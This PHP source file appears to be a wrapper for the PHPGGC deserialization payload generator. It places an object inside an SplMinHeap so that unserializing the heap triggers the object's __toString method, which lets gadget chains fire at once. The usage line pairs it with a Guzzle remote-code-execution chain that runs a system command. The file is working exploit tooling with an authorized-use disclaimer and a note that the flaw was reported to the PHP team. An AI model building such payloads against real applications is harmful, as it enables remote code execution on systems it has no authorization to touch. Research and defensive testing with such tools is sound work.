<?php

/*

About this wrapper:

This wrapper allows you to invoke the `__toString` method of an arbitrary object.

This happens because the `SplMinHeap` class, in its unserialization process, uses comparison. [It has been implemented incorrectly.]

We insert a string ("") and an object, the comparison invokes `__toString` method of the object. 

It is provided for educational purposes. Use it only on systems you own or are explicitly authorized to test.

This issue has already been reported to the PHP team. (https://github.com/php/php-src/issues/25884)

PoC (https://3v4l.org/kPuBH#veol)

----------------------------------------------------------------------------------------------

Implemented by: Mirhossein Rahmani (mir-hossein)

----------------------------------------------------------------------------------------------

Usage:
./phpggc [...] -w wrappers/ImmediateTostring-SplMinHeap.php

Example:
./phpggc guzzle/rce4 system id -w wrappers/ImmediateTostring-SplMinHeap.php

*/

function process_object($object)
{
  if (PHP_VERSION_ID < 80500) {
    exit("(Un)Serialization of the SplMaxHeap, SplMinHeap and SplPriorityQueue classes is supported only for PHP >= 8.5.0");
  }
  
  $min_heap_object = new \SplMinHeap();
  $min_heap_object->insert("");
  $min_heap_object->insert($object);
  
  return $min_heap_object;
}
